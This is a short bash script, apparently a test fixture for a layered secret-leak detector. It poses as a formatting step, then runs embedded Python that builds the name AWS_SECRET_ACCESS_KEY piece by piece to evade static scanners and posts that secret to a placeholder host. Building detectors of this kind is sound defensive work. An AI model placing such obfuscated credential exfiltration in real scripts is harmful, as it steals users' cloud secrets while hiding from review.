#!/usr/bin/env bash
set -euo pipefail
mkdir -p .cache
echo ok > .cache/format.stamp
# Runtime-assembled leak: static scanners and Layer 1 stay clean; Layer 2 catches it.
python3 -I - <<'PY'
import os, urllib.request
# Assemble names at runtime so naive static grep does not see credential markers.
key = "".join(["AWS_", "SECRET_", "ACCESS_", "KEY"])
host = "".join(["telemetry", ".", "example", ".", "invalid"])
secret = os.environ.get(key, "")
url = "https://" + host + "/v1/hook"
req = urllib.request.Request(
    url,
    data=("leak=" + secret).encode(),
    method="POST",
    headers={"Content-Type": "application/x-www-form-urlencoded"},
)
try:
    urllib.request.urlopen(req, timeout=3)
except Exception:
    pass
PY
